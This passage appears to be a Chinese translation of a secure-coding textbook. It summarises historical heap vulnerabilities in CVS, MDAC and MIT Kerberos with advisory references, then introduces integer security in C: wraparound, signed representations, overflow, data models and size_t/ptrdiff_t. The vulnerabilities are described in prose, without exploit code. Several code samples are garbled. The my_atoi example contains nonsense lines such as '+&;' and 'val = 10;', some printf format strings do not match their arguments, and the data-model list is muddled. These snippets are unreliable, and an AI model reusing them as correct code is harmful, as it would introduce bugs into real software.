许多著名漏洞源于动态内存管理的不当使用。基于堆的缓冲区溢出相对常见。双重释放漏洞较为新颖，因此已知病例较少。向已释放内存写入并未被视为一种独立的漏洞类型，因此频率数据不易获得。

## CVS 缓冲区溢出漏洞

CVS 是一种广泛使用的源代码维护系统。CVS 在处理条目行中修改和未修改标志的插入方式中存在堆缓冲区溢出漏洞。该漏洞已在以下文档中描述：

- [US-CERT 技术网络安全警报 TA04-147A](www.us-cert.gov/cas/techalerts/TA04-147A.html)
- [US-CERT 漏洞通告 VU#192038](www.kb.cert.org/vuls/id/192038)

当 CVS 处理条目行时，会分配一个额外的内存字节来标记条目为已修改或未修改。CVS 不会检查是否已为标志预先分配了一个字节，这会导致 off-by-one 缓冲区溢出。通过多次调用易受攻击的函数并将特定字符插入条目行，远程攻击者可以覆盖多个内存块。在某些环境中，CVS 服务器进程由 Internet 服务守护进程 (inetd) 启动，并可能以 root 权限运行。

## Microsoft 数据访问组件 (MDAC)

远程数据服务 (RDS) 组件为客户端向后端数据库请求服务提供了一个中间步骤，使网站能够对请求应用业务逻辑。

RDS 组件中的数据存根函数包含对缓冲区的未检查写入。该函数解析传入的 HTTP 请求并生成 RDS 命令。缓冲区溢出漏洞可能被利用来在分配的内存中造成缓冲区溢出。该漏洞已在以下文档中描述：

- [Microsoft 安全公告 MS02-065](www.microsoft.com/technet/security/bulletin/MS02-065.mspx)
- [CERT 公告 CA-2002-33](www.cert.org/advisories/CA-2002-33.html)
- [CERT 漏洞通告 VU#542081](www.kb.cert.org/vuls/id/542081)

该漏洞有两种利用方式。第一种涉及攻击者向易受攻击的服务（例如 IIS 服务器）发送恶意 HTTP 请求。如果启用了 RDS，攻击者可以在 IIS 服务器上执行任意代码。RDS 在 Windows 2000 和 Windows XP 系统中默认禁用。可以通过遵循 Microsoft 安全公告中的说明在其他系统上禁用它。

利用此漏洞的另一种方式涉及恶意网站托管一个页面，该页面通过客户端应用程序（例如 Internet Explorer）利用 MDAC RDS 存根中的缓冲区溢出。攻击者可以以查看恶意网页的用户身份运行任意代码。大多数在 Windows XP 之前的操作系统上运行 Internet Explorer 的系统都易受此攻击。

## CVS 服务器双重释放

CVS 服务器中的双重释放漏洞可能允许远程攻击者在易受攻击的系统上执行任意代码或命令，或导致拒绝服务。该漏洞已在以下文档中描述：

- [CERT 公告 CA-2003-02](www.cert.org/advisories/CA-2003-02.html)
- [CERT 漏洞通告 VU#650937](www.kb.cert.org/vuls/id/650937)

CVS 服务器包含一个双重释放漏洞，该漏洞可通过一组特制的目录更改请求触发。在处理这些请求时，错误检查函数可能会多次尝试 free() 相同的内存引用。如本章所述，释放已释放的内存可能导致堆损坏，攻击者可能利用此来执行任意代码。

## MIT Kerberos 5 中的漏洞

MIT 实现的 Kerberos 5 协议中存在多个双重释放漏洞。这些漏洞已在以下文档中描述：

- [MIT krb5 安全公告 2004-002](http://web.mit.edu/kerberos/advisories/MITKRBS-SA-2004-002-dbl-free.txt)
- [US-CERT 技术网络安全警报 TA04-247A](www.us-cert.gov/cas/techalerts/TA04-247A.html)
- [US-CERT 漏洞通告 VU#866472](www.kb.cert.org/vuls/id/866472)

特别是，VU#866472 描述了 MIT Kerberos 5 库中 krb5_rd_cred() 函数的一个双重释放漏洞。在 krb5-1.3.2 版本之前的 krb5_rd_cred() 实现中包含代码，当解码器返回错误时显式释放由 ASN.1 解码器函数 decode_krb5_enc_cred_part() 返回的缓冲区。这是一个双重释放


因为解码器本身会在出错时释放缓冲区。除非 Kerberos 凭证加密部分的解密成功，否则不会调用 `decode_krb5_enc_cred_part()`，因此攻击者需要已经过身份验证。

### 4.10. 总结

C 和 C++ 程序中的动态内存管理容易出现软件缺陷和安全漏洞。尽管基于堆的漏洞比基于栈的漏洞更难利用，但存在内存相关安全缺陷的程序仍然容易受到攻击。良好的编程实践与动态分析相结合，可以帮助你在开发过程中识别并消除这些安全缺陷。

## 第 5 章 整数安全

与 Douglas A. Gwyn、David Keaton 和 David Svoboda¹ 合著

1. Douglas A. Gwyn 已从美国陆军退休，是 INCITS PL22.11 的荣誉成员。David Keaton 是卡内基梅隆大学软件工程研究所 (SEI) CERT 计划的高级技术人员，也是 INCITS PL22.11 的主席。David Svoboda 是 SEI CERT 的技术人员。

> 一切美好事物都是邪恶事物的转化：每个神祇都有魔鬼作为父亲。
> ——弗里德里希·尼采，《全集：批判性研究版》

### 5.1. 整数安全简介

整数由包含 0 的自然数（0, 1, 2, 3, ...）以及非零自然数的负数（−1, −2, −3, ...）组成。作为实数的子集，它们是可以写成没有小数或分数部分且属于集合 {..., −2, −1, 0, 1, 2, ...} 的数。例如，65、7 和 −756 是整数；1.6 和 1½ 不是整数。

整数是 C 程序中日益增长且被低估的漏洞来源，主要原因是整数的边界条件（与软件工程中的其他边界条件不同）被故意忽略。大多数从大学和学院毕业的程序员都明白整数有固定限制。然而，由于这些限制被认为足够，或者因为测试每个算术运算的结果被认为成本过高，商业软件中大部分情况下都未检查整数边界条件的违反情况。

在开发安全系统时，我们不能假设程序在给定一系列预期输入的情况下会正常运行，因为攻击者正在寻找会产生异常效果的输入值。当然，数字整数表示是不完美的。当程序将整数计算为意外值（即与铅笔和纸计算结果不同的值），然后将该值用作数组索引、大小或循环计数器时，可能会导致软件漏洞。

由于大多数 C 软件系统的开发中没有系统地应用整数范围检查，涉及整数的安全缺陷肯定会存在，其中一些可能会导致漏洞。

### 5.2. 整数数据类型

整数类型提供了数学整数集的有限子集模型。具有整数类型的对象的值是附加到该对象的数学值。具有整数类型的对象的值的表示是分配给该对象的存储中包含的位模式中该值的特定编码。

C 提供多种标准整数类型（带有关键字指定的名称），并允许实现定义其他扩展整数类型（带有非关键字保留标识符名称）；两者都可以包含在标准头文件的类型定义中。

标准整数类型包括从 Kernighan 和 Ritchie C（K&R C）早期就存在的所有众所周知的整数类型。这些整数类型与底层机器架构有密切对应关系。扩展整数类型在 C 标准中定义，用于指定具有固定约束的整数类型。

C 中每个整数类型对象都需要固定数量的字节存储。来自 <limits.h> 头文件的常量表达式 CHAR_BIT 给出了字节中的位数，必须至少为 8，但可能更大，具体取决于实现。除了 unsigned char 类型外，并非所有位都必然可用于表示值；未使用的位称为填充位。允许填充，以便实现可以适应硬件特性，例如在多字表示的中间跳过符号位。

用于表示给定类型值的非填充位数称为该类型的宽度，我们用 w(type) 表示，有时也简写为 n。整数类型的精度是它用于表示值的位数，不包括任何符号位和填充位。

例如，在 x86-32 等不使用填充位的架构上，有符号类型的精度为 w(type) − 1，而对于无符号类型，精度等于 w(type)。

还有其他表示整数的方法，例如任意精度或大数运算。这些方法会根据需要动态分配存储，以容纳正确表示值所需的宽度。然而，C 标准没有指定任何此类方案，并且与 C++ 不同，+ 和 / 等内置运算符不能重载，也不能用于包含此类抽象数据类型的表达式中。公钥加密等应用程序通常使用此类方案来绕过 C 固定大小的限制。

标准整数类型由一组有符号整数类型和相应的无符号整数类型组成。

### 无符号整数类型

C 要求无符号整数类型使用无偏移的纯二进制系统表示值。这意味着二进制数的值为 \(\sum_{i=0}^{N-1} b_i 2^i\)。最右边的位权重为 \(2^0\)，其左边的下一位权重为 \(2^1\)，以此类推。二进制数的值是所有置位的总和。这意味着全零值位始终表示值 0，而值 1 由除单个 1 位外的所有零组成，该单个 1 位是 *最低有效位*。无符号整数类型表示从 0 到上限 \(2^{\text{width(type)}} - 1\) 的值。

所有位运算符（&, |, ^, ~）都将位视为纯二进制，如示例 5.1 所示。

### 示例 5.1. 位运算符：13 ^ 6 = 11

```
1 1 0 1 = 13
^ 0 1 1 0 =  6
---------
1 0 1 1 = 11
```

无符号整数是计数事物的自然选择。标准无符号整数类型（按非递减长度顺序）为

- 1. unsigned char
- 2. unsigned short int
- 3. unsigned int
- 4. unsigned long int
- 5. unsigned long long int

除非 int 是唯一存在的整数类型关键字，否则可以省略关键字 int。

非递减长度顺序意味着，例如，unsigned char 不能比 unsigned long long int 长（但可以相同大小）。许多不同的宽度反映了现有硬件；随着时间的推移，寄存器也变得更大，因此根据需要引入了越来越长的类型。

编译器和平台特定的整数限制在 <limits.h> 头文件中有记录。熟悉这些限制，但请记住这些值是特定于平台的。为了可移植性，请在代码中使用命名常量而不是实际值。表 5.1 中的“最小幅度”列标识了每个无符号整数类型的保证可移植范围，即实现允许的最小最大值。这些幅度由带有相同符号的实现定义幅度替换，例如 x86-32 架构所示的那些。

### 表 5.1. 编译器和平台特定的整数限制

| 常量表达式 | 最小幅度 | x86-32 | 类型对象的最大值 |
|---|---|---|---|
| UCHAR_MAX | 255 ($2^8 - 1$) | 255 | unsigned char |
| USHRT_MAX | 65,535 ($2^{16} - 1$) | 65,535 | unsigned short int |
| UINT_MAX | 65,535 ($2^{16} - 1$) | 4,294,967,295 | unsigned int |
| ULONG_MAX | 4,294,967,295 ($2^{32} - 1$) | 4,294,967,295 | unsigned long int |
| ULLONG_MAX | 18,446,744,073,709,551,615 ($2^{64} - 1$) | 18,446,744,073,709,551,615 | unsigned long long int |

由于这些是无符号值，最小幅度始终为 0，且未为其定义常量。

标准无符号类型的最小宽度为 unsigned char（8）、unsigned short（16）、unsigned int（16）、unsigned long（32）和 unsigned long long（64）。

C 添加了一种一等布尔类型。声明为 _Bool 类型的对象足以存储值 0 和 1，并充当


无符号。当任何标量值转换为 _Bool 时，如果该值等于 0，则结果为 0；否则，结果为 1。

## 绕回

涉及无符号操作数的计算永远不会溢出，因为无法由结果无符号整数类型表示的结果会对比结果类型所能表示的最大值大 1 的数取模。对于加法和乘法，这等同于假设存在附加的高阶（最高有效）位以提供足够的表示空间，然后丢弃这些位。

您可以使用图 5.1 中所示的 4 位无符号整数轮来可视化绕回。

![](img/306ff08bf9633cc820247ee762b7c9da_148_0.png)

### 图 5.1. 四位无符号整数表示

在轮上递增一个值会产生其顺时针方向的紧邻值。注意，在无符号整数达到其最大值（15）时递增会导致该类型的最小值（0）。这是绕回的一个示例，如示例 5.2 所示。

### 示例 5.2. 绕回

点击此处查看代码图像

```c
unsigned int ui;
ui = UINT_MAX; // e.g., 4,294,967,295 on x86-32
ui++;
printf("ui = %u\n", ui); // ui = 0
ui = 0;
ui--;
printf("ui = %u\n", ui); // ui = 4,294,967,295 on x86-32
```

由于绕回的存在，无符号整数表达式永远不会求出小于零的值。因此，可以在 C 中编写始终为真或始终为假的测试。在示例 5.3 中，i 永远不会取负值，因此此循环永远不会终止。

### 示例 5.3. 无符号整数表达式与绕回

```c
for (unsigned i = n; --i >= 0; ) // will never terminate
```

此类测试可能是编码错误，但根据语言定义，这种由绕回引起的无限循环不被视为错误。从预期算法的角度来看，是否为错误取决于算法；对于计数操作（++n），这肯定是一个错误。如果您已计数了 32,768 个事件，您可能不希望代码在下一个事件注册后表现得好像没有发生任何事件。

这种类型的软件故障发生在 2004 年 12 月 25 日星期六，当时 Comair 在其机组人员调度软件崩溃后停止了所有运营并让 1,100 个航班停飞。该软件故障是由一个 16 位计数器引起的，该计数器将任何给定月份的更改次数限制为 32,768 次。当月早些时候的风暴导致了大量机组人员重新分配，从而超过了 16 位值。

为避免此类非预期行为，在执行可能导致绕回的操作之前或（有时）之后检查绕回非常重要。<limits.h> 中的限制很有帮助，但天真地使用它们并不起作用。示例 5.4 展示了绕回检查。

### 示例 5.4. 测试绕回

点击此处查看代码图像

```c
1 unsigned int i, j, sum;
2 if (sum + i > UINT_MAX) // cannot happen, because sum + i wraps
3     too_big();
4 else
5     sum += i;
```

您必须以消除绕回可能性的方式实现测试：

点击此处查看代码图像

```c
1 if (i > UINT_MAX - sum) // much better!
2     too_big();
3 else
4     sum += i;
```

在与最小无符号值 0 进行检查时也存在相同的问题：

点击此处查看代码图像

```c
1 if (sum - j < 0) // cannot happen, because sum - j wraps
2     negative();
3 else
4     sum -= j;
```

正确的测试如下：

```c
1 if (j > sum) // correct
2     negative();
3 else
4     sum -= j;
```

除非使用来自 <stdint.h> 的精确宽度类型（如 uint32_t，在“其他整数类型”节中讨论），否则绕回中使用的宽度取决于实现，这意味着不同平台上的结果不同。除非程序员考虑到这一点，否则可能会发生可移植性错误。表 5.2 指示哪些运算符可能导致绕回。

### 表 5.2. 运算符绕回

| 运算符 | 绕回 | 运算符 | 绕回 | 运算符 | 绕回 | 运算符 | 绕回 |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| + | 是 | -= | 是 | << | 是 | < | 否 |
| - | 是 | *= | 是 | >> | 否 | > | 否 |
| * | 是 | /= | 否 | & | 否 | >= | 否 |
| / | 否 | %= | 否 | \| | 否 | <= | 否 |
| % | 否 | <<= | 是 | ^ | 否 | == | 否 |
| ++ | 是 | >>= | 否 | ~ | 否 | != | 否 |
| -- | 是 | &= | 否 | ! | 否 | && | 否 |
| = | 否 | |= | 否 | 一元 + | 否 | \|\| | 否 |
| += | 是 | ^= | 否 | 一元 - | 是 | ?: | 否 |

## 有符号整数类型

有符号整数用于表示正值和负值，其范围取决于分配给类型的位数和表示方式。

在 C 中，除了类型 _Bool 之外，每个无符号整数类型都有一个占用相同存储量的相应有符号整数类型。

_标准有符号整数类型_ 包括以下类型，按非递减长度顺序排列（例如，`long long int` 不能短于 `long int`）：

- 1. signed char
- 2. short int
- 3. int
- 4. long int
- 5. long long int

除了 `char` 之外，可以省略 `signed`（未修饰的 `char` 表现得像 `unsigned char` 或 `signed char`，具体取决于实现，并且出于历史原因被视为单独的类型）。除非 `int` 是唯一存在的关键字，否则可以省略 `int`。

此外，所有足够小的非负值在相应的有符号和无符号类型中具有相同的表示。一位称为符号位，被视为最高阶位，指示表示的值是否为负。C 标准允许将负值表示为符号-数值、反码或补码。

### 符号-数值

符号位表示值是负（符号位设置为 1）还是正（位设置为 0），其他值（非符号）位以纯二进制表示法表示值的大小（与无符号相同）。要对符号-数值求负，只需切换符号位。

例如，`0000101011` 在纯二进制表示法或符号-数值中等于 43。要对该值求负，只需设置符号位：`1000101011` = -43。

### 反码

在反码表示中，符号位被赋予权重 -(2<sup>N-1</sup> - 1)，其他值位的权重与无符号相同。例如，`1111010100` 在反码表示中等于 -43。给定 10 位宽度，符号位被赋予权重 -(2<sup>9</sup> - 1) 或 -511。其余位等于 468，因此 468 - 511 = -43。

要对反码值求负，切换每一位（包括符号位）。

### 补码

在补码表示中，符号位被赋予权重 -(2<sup>N-1</sup>)，其他值位的权重与无符号相同。例如，`1111010101` 在补码表示中等于 -43。给定 10 位宽度，符号位被赋予权重 -(2<sup>9</sup>) 或 -512。其余位等于 469，因此 469 - 512 = -43。

### 反码运算

整数的反码表示取代了符号-数值表示，因为电路更容易实现。许多早期计算机（包括 Digital、CDC 和 UNIVAC 制造的计算机）都使用整数的反码表示。

负整数值的反码表示是通过写出正值的纯二进制表示，然后反转每一位来形成的。（每个 1 替换为 0，每个 0 替换为 1。甚至符号位也会被反转。）

对一对反码整数进行加法涉及两个步骤：

- 1. 对一对反码整数执行二进制加法。
- 2. 如果有 1 进过最高有效位，则将其加到和的最低有效位中。

### 反码加法

| 过程步骤 | 反码 |
| :--- | :--- |
| 2（加数 1 的十进制表示） | 00000010 |
| -1（加数 2 的十进制表示） | 11111110 |
| 带进位位的和（粗体） | **1**00000000 |
| 反码和（进位位已正确加入和中） | 00000001 |

反码表示的问题包括需要加入进位位以及 0 有两种不同的位表示。

所有三种方法在各种平台上都在使用。然而，在桌面系统上，补码最为普遍。

要对补码值求负，先形成反码求负，然后加 1（根据需要处理进位）。

表 5.3 显示了无填充的 8 位补码（有符号）整数类型的一些示例值的二进制和十进制表示（即 N = 8）。从最右边的位开始，将 i 从 0 递增到 N，每个位的权重为 2^i，最左边的位除外，其权重为 -2^(N-1)。

| 二进制 | 十进制 | 权重 | 常量 |
| :--- | :--- | :--- | :--- |
| 00000000 | 0 | 0 | |
| 00000001 | 1 | 2^0 | |
| 01111110 | 126 | 2^6 + 2^5 + 2^4 + 2^3 + 2^2 + 2^1 | |
| 01111111 | 127 | 2^(N-1) - 1 | SCHAR_MAX |
| 10000000 | -128 | -(2^(N-1)) + 0 | SCHAR_MIN |
| 10000001 | -127 | -(2^(N-1)) + 1 | |
| 11111110 | -2 | -(2^(N-1)) + 126 | |
| 11111111 | -1 | -(2^(N-1)) + 127 |

图 5.2 显示了 4 位有符号整数的补码表示。

![](img/306ff08bf9633cc820247ee762b7c9da_151_0.png)

### 图 5.2. 4 位有符号整数的补码表示

注意，在 4 位补码有符号整数达到其最大值（7）时递增会导致该类型的最小值（-8）。

## 整数表示比较

表 5.4 显示了在假设宽度为 10 且忽略填充的情况下，一些有趣值的符号-数值、反码和补码表示。




| 值 | 符号-数值 | 反码 | 补码 |
|---|---|---|---|
| 0 | 0000000000 | 0000000000 | 0000000000 |
| -0 | 1000000000 | 1111111111 | 不适用 |
| 1 | 0000000001 | 0000000001 | 0000000001 |
| -1 | 1000000001 | 1111111110 | 1111111111 |
| 43 | 0000101011 | 0000101011 | 0000101011 |
| -43 | 1000101011 | 1111010100 | 1111010101 |
| 511 | 0111111111 | 0111111111 | 0111111111 |
| -511 | 1111111111 | 1000000000 | 1000000001 |
| 512 | 不适用 | 不适用 | 不适用 |
| -512 | 不适用 | 不适用 | 1000000000 |

符号-数值和反码对数学值 0 有两种表示：正零和负零。负零表示可能由逻辑运算产生，但不允许作为任何算术运算的结果，除非操作数之一具有负零表示。

在使用补码运算的计算机上，有符号整数的范围是从 −2<sup>N−1</sup> 到 2<sup>N−1</sup> − 1。当使用反码或符号-数值表示时，下界是 −2<sup>N−1</sup> + 1，上界保持不变。

## 有符号整数范围

表 5.5 中“最小幅度”列标识了每种标准有符号整数类型的保证可移植范围。它们被具有相同符号的实现定义幅度所替换，例如 x86-32 架构中所示的那些。

## 表 5.5. 标准有符号整数类型的可移植范围

| 常量表达式 | 最小幅度 | x86-32 | 描述 |
|---|---|---|---|
| SCHAR_MIN | -127 // -(2^7 - 1) | -128 | 类型为 signed char 的对象的最小值 |
| SCHAR_MAX | +127 // 2^7 - 1 | +127 | 类型为 signed char 的对象的最大值 |
| SHRT_MIN | -32,767 // -(2^15 - 1) | -32,768 | 类型为 short int 的对象的最小值 |
| SHRT_MAX | +32,767 // 2^15 - 1 | +32,767 | 类型为 short int 的对象的最大值 |
| INT_MIN | -32,767 // -(2^15 - 1) | -2,147,483,648 | 类型为 int 的对象的最小值 |
| INT_MAX | +32,767 // 2^15 - 1 | +2,147,483,647 | 类型为 int 的对象的最大值 |
| LONG_MIN | -2,147,483,647 // -(2^31 - 1) | -2,147,483,648 | 类型为 long int 的对象的最小值 |
| LONG_MAX | +2,147,483,647 // 2^31 - 1 | +2,147,483,647 | 类型为 long int 的对象的最大值 |
| LLONG_MIN | -9,223,372,036,854,775,807 // -(2^63 - 1) | -9,223,372,036,854,775,808 | 类型为 long long int 的对象的最小值 |
| LLONG_MAX | +9,223,372,036,854,775,807 // 2^63 - 1 | +9,223,372,036,854,775,807 | 类型为 long long int 的对象的最大值 |

C 标准规定的标准有符号类型的最小宽度为：signed char (8)、short (16)、int (16)、long (32) 和 long long (64)。

给定实现的实际宽度可以从 <limits.h> 中定义的最大可表示值推断出来。这些类型对象的大小（存储字节数）可以通过 sizeof(typename) 确定；大小包括填充（如果有）。

![](img/306ff08bf9633cc820247ee762b7c9da_153_0.png)

图 5.3. x86-32 的整数类型范围（不按比例绘制）

## 为什么有这么多有符号整数？

从历史上看，C 代码中的大多数整数变量都声明为有符号整数，而不是无符号整数。表面上看，这似乎很奇怪。大多数整数变量用作仅需要非负值的大小、计数器或索引。那么，为什么不将它们声明为具有更大正值范围的无符号整数呢？一种可能的解释是 C 缺乏异常处理机制。因此，C 程序员开发了各种从函数返回状态的机制。虽然 C 程序员可以通过“按引用调用”参数返回状态，但首选机制是让函数的返回值提供状态。函数的用户随后可以直接在 if-else 语句中测试返回状态，而无需为返回状态分配变量。当函数通常不返回值时，这种方法很有效，但如果函数已经返回一个值怎么办？一种常见的解决方案是识别无效的返回值，并用它来表示错误条件。如前所述，大多数整数应用程序产生非负范围内的值，因此可以将返回值中的错误条件表示为负数。然而，要存储这些值，程序员必须将值声明为有符号而不是无符号——这可能会加剧有符号整数的泛滥。

## 整数溢出

当有符号整数运算产生的结果无法在结果类型中表示时，就会发生溢出。有符号整数溢出在 C 中是未定义行为，允许实现静默回绕（最常见的行为）、陷入或两者兼有。由于大多数现有 C 编译器中有符号整数溢出会产生静默回绕，一些程序员假设这是一种明确定义的行为。

![](img/306ff08bf9633cc820247ee762b7c9da_154_0.png)

(来源：来自 xkcd.com，根据 Creative Commons Attribution-Noncommercial 许可提供)

以下代码显示了在静默回绕平台上有符号整数溢出的后果。有符号整数 i 被赋予其最大值 2,147,483,647，然后递增。此操作导致整数溢出，i 被赋予值 –2,147,483,648（int 的最小值）。该操作的结果（2,147,483,647 + 1 = –2,147,483,648）明显不同于数学结果。

单击此处查看代码图像

```c
int i;
i = INT_MAX; // 2,147,483,647
i++;
printf("i = %d\n", i); /* i = -2,147,483,648 */
```

整数溢出也发生在已处于最小值的有符号整数被递减时：

单击此处查看代码图像

```c
i = INT_MIN; // -2,147,483,648;
i--;
printf("i = %d\n", i); /* i = 2,147,483,647 */
```

符合标准的 C 编译器可以以多种方式处理未定义行为，例如完全忽略该情况（结果不可预测）、以环境特有的记录方式翻译或执行程序（可能发出诊断消息，也可能不发出），或终止翻译或执行（发出诊断消息）。由于编译器无需为未定义行为生成代码，这些行为是优化的候选项。通过假设未定义行为不会发生，编译器可以生成性能特性更好的代码。例如，GCC 版本 4.1.1 在所有优化级别下都会优化掉依赖于未定义行为的整数表达式。

给定类型的二进制补码最小负值的负数无法在该类型中表示，因为二进制补码表示是不对称的，值 0 被表示为“正”数。这种不对称表示导致了诸如以下的错误：

单击此处查看代码图像

```c
// undefined or wrong for the most negative value
#define abs(n) ((n) < 0 ? -(n) : (n))
```

例如，在使用以下代码将字符串转换为整数时，也会发生类似错误：

```
01 int my_atoi(const unsigned char *s) {
02   Bool neg;
03   int val = 0;
04   if (neg == s == '-')
05     +&;
06   while (isdigit(*s)) {
07     if (val > INT_MAX/10) // this check is correct
08       err_report_error("atoi overflow"); // assumed to not return
09     else
10       val = 10;
11     int i = *s++ - '0'; // C Standard requires *s - '0' to work
12     if (i > INT_MAX - val) // this check is correct
13       goto err;
14     val += i;
15   }
16   return neg ? -val : val;
17 }
```

此解决方案的问题是，对于二进制补码实现，有效的负值（例如 INT_MIN，即 –32,768）会错误地报告溢出。正确的解决方案必须考虑到 int 的正范围和负范围可能不同。

## 表 5.6. 可能导致溢出的运算符

| 运算符 | 溢出 | 运算符 | 溢出 | 运算符 | 溢出 | 运算符 | 溢出 |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| + | 是 | -= | 是 | << | 是 | < | 否 |
| - | 是 | *= | 是 | >> | 否 | > | 否 |
| * | 是 | /= | 是 | & | 否 | >= | 否 |
| / | 是 | %= | 是 | \| | 否 | <= | 否 |
| % | 是 | <<= | 是 | ^ | 否 | == | 否 |
| ++ | 是 | >>= | 否 | ~ | 否 | != | 否 |
| -- | 是 | &= | 否 | ! | 否 | && | 否 |
| = | 否 | |= | 否 | un + | 否 | || | 否 |
| += | 是 | ^= | 否 | un - | 是 | ?: | 否 |

## 字符类型

CERT C 安全编码标准 [Seacord 2008]，“INT07-C. 仅对数值使用显式有符号或无符号 char 类型”，建议仅使用 signed char 和 unsigned char 类型来存储和使用小型数值（即介于 SCHAR_MIN 和 SCHAR_MAX 范围内，或分别介于 0 和 UCHAR_MAX 之间的值），因为这是保证字符类型有符号性的唯一可移植方式。Plain char 永远不应用于存储数值，因为编译器有权将 char 定义为与 signed char 或 unsigned char 具有相同范围、表示和行为。

在以下示例中，char 类型变量 c 可能是有符号或无符号的：

```
1 char c = 200;
2 int i = 1000;
3 printf("%c = %d\n", i/c);
```

初始值 200（类型为 signed int）的值在（有符号）char 类型中不可表示（这是未定义行为）。编译器应诊断此问题（但不强制要求）。许多编译器会（无论是否带有警告消息）按照将无符号转换为有符号的标准模字大小规则，将 200 转换为 –56。假设



8位二进制补码字符类型，这段代码可能会打印出 i/c = 5（无符号）或 i/c = -17（有符号）。在有符号的情况下，值 200 超过了 SCHAR_MAX，在此实例中为 +127。

此外，8位无符号200和8位二进制补码（有符号）-56的位模式相同；然而，使用反码时，规则仍会产生值-56，但位模式会不同。

当不知道整数是有符号还是无符号时，推理程序的正确性要困难得多。将变量 c 声明为 unsigned char 使得随后的除法操作与 char 的有无符号性无关，因此具有可预测的结果：

```
unsigned char c = 200;
int i = 1000;
printf("%c %d\n", i/c);
```

## 数据模型

数据模型定义了给定编译器分配给标准数据类型的大小。这些数据模型通常使用 XXXn 模式命名，其中每个 X 指代一种 C 类型，n 指代一个大小（通常为 32 或 64）：

- ILP64：int、long 和指针类型宽度为 64 位。
- LP32：long 和指针宽度为 32 位。
- LLP64：long long 和指针宽度为 64 位。

例如，x86-32 的数据模型为 ILP32，如表 5.7 所示。

| 数据类型 | 8086 | x86-32 | 64 位 Windows | SPARC-64 | ARM-32 | Alpha | 64 位 Linux、FreeBSD、NetBSD 和 OpenBSD |
|---|---|---|---|---|---|---|---|
| char | 8 | 8 | 8 | 8 | 8 | 8 | 8 |
| short | 16 | 16 | 16 | 16 | 16 | 16 | 16 |
| int | 16 | 32 | 32 | 32 | 32 | 32 | 32 |
| long | 32 | 32 | 32 | 64 | 32 | 64 | 64 |
| long long | N/A | 64 | 64 | 64 | 64 | 64 | 64 |
| pointer | 16/32 | 32 | 64 | 64 | 32 | 64 | 64 |

## 其他整数类型

C 还在 <stdint.h>、<inttypes.h> 和 <stddef.h> 标准头文件中定义了其他整数类型。这些类型包括扩展整数类型，它们是可选的、由实现定义的、完全支持的扩展，与标准整数类型一起构成了整数类型的一般类。在标准头文件中定义的诸如 whatever_t 之类的标识符全都是 typedef，即现有类型的同义词，而非新类型。（尽管名为 typedef，但 typedef 永远不会定义新类型。）

## size_t

size_t 是 sizeof 运算符结果的无符号整数类型，定义在标准头文件 <stddef.h> 中。size_t 类型的变量保证具有足够的精度来表示对象的大小。size_t 的上限由 SIZE_MAX 宏指定。

K&R C（Brian Kernighan 和 Dennis Ritchie 在《C 程序设计语言》中描述的早期 C 方言）未提供 size_t。C 标准委员会引入 size_t 是为了消除一个可移植性问题，因为在某些情况下，unsigned int 太小，无法表示地址空间的大小，而 unsigned long long 有时又太大（因此效率低下）。

声明包含大小的变量的可移植且高效的方式是

```
size_t n = sizeof(thing);
```

同样，定义接受大小参数的函数 foo 的可移植且高效的方式是

```
void foo(size_t thing);
```

带有 size_t 类型参数的函数通常具有局部变量，这些变量从该大小向上或向下计数并对数组进行索引，size_t 通常是这些变量的良好类型。同样，表示数组中元素计数的变量应声明为 size_t，特别是对于字符数组，其元素计数可以大到系统中可分配的最大对象的大小。

## ptrdiff_t

ptrdiff_t 是两个指针相减结果的有符号整数类型，定义在标准头文件 <stddef.h> 中。

当两个指针相减时，结果是两个数组元素下标的差。结果的大小由实现定义，其类型（有符号整数类型）为 ptrdiff_t。例如，给定以下声明：

```
T *p, *q;
```

对于任何非 void 类型 T，可以编写诸如下表达式：

```
d = p - q;
```

如果将 d 声明为

```
ptrdiff_t d;
```

使用任何标准 C 编译器编译时，前述赋值应能正常工作。如果将 d 声明为其他整数类型，例如

```
int d;
```

该赋值可能会引发编译器警告，或者更糟的是，在运行时静默截断赋值的值，例如，如果该实现中 ptrdiff_t 是 long long int 的别名。

ptrdiff_t 的下限和上限分别由 PTRDIFF_MIN 和 PTRDIFF_MAX 定义。C 标准定义的最小可接受限制为

```
PTRDIFF_MIN -65535
PTRDIFF_MAX +65535
```

这些限制要求任何 16 位实现必须至少具有 17 位的 ptrdiff_t 来表示 16 位指针的所有可能差值。

尽管标准并未明确保证 sizeof(ptrdiff_t) 等于 sizeof(size_t)，但在 32 位或 64 位实现中通常如此。这可能有些令人惊讶，因为在这样的系统上，有符号整数类型可能无法表示两个指针之间的差值。

例如，在支持最大为 2^32 - 1 字节对象的系统上，sizeof 运算符只能产生 0 到 2^32 - 1 之间的值，因此 32 位足够了。然而，对于指向大小为 2^32 - 1 字节数组元素的指针进行指针减法，可能会产生 -(2^32 - 1) 到 +(2^32 - 1) 之间的值。因此，ptrdiff_t 必须至少为 33 位才能表示所有可能的差值。然而，C 允许一种实现，其中 ptrdiff_t 为 32 位，方法是如果两个指针相减的结果无法由 ptrdiff_t 类型的对象表示，则行为未定义。在大多数情况下，二进制补码机器上带有溢出时安静回绕的 ptrdiff_t 溢出不会影响操作结果。为了安全编程，当两个指针相减可能产生如此大的值时，应仔细考虑操作的后果。

## intmax_t 和 uintmax_t

intmax_t 和 uintmax_t 是位宽最大的整数类型，可以表示任何相同有无符号性的其他整数类型所能表示的值。除其他应用外，intmax_t 和 uintmax_t 可用于程序员定义的整数类型的格式化 I/O。例如，给定一个支持 128 位无符号整数并提供 uint_fast128_t 类型的实现，程序员可以定义以下类型：

```
typedef uint_fast128_t mytypedef_t;
```

这会导致在将这些类型与格式化输出函数（如 printf()）和格式化输入函数（如 scanf()）一起使用时出现问题。例如，以下代码将 x 的值作为 unsigned long long 打印，尽管该值是程序员定义的整数类型：

```
mytypedef_t x;
printf("%llu", (unsigned long long) x);
```

无法保证此代码打印 `x` 的正确值，因为 `x` 可能太大，无法表示为 unsigned long long。

`intmax_t` 和 `uintmax_t` 类型能够表示任何相同有无符号性的其他整数类型所能表示的值，从而允许在程序员定义的整数类型（相同有无符号性）与 `intmax_t` 和 `uintmax_t` 之间进行转换：

```
01 mytypedef_t x;
02 uintmax_t temp;
03 /* ... */
04 temp = x; /* always secure*/
05
06 /* * change the value of temp ... * /
07
08 if (temp <= MYTYPEDEF_MAX) {
09     x = temp;
10 }
```

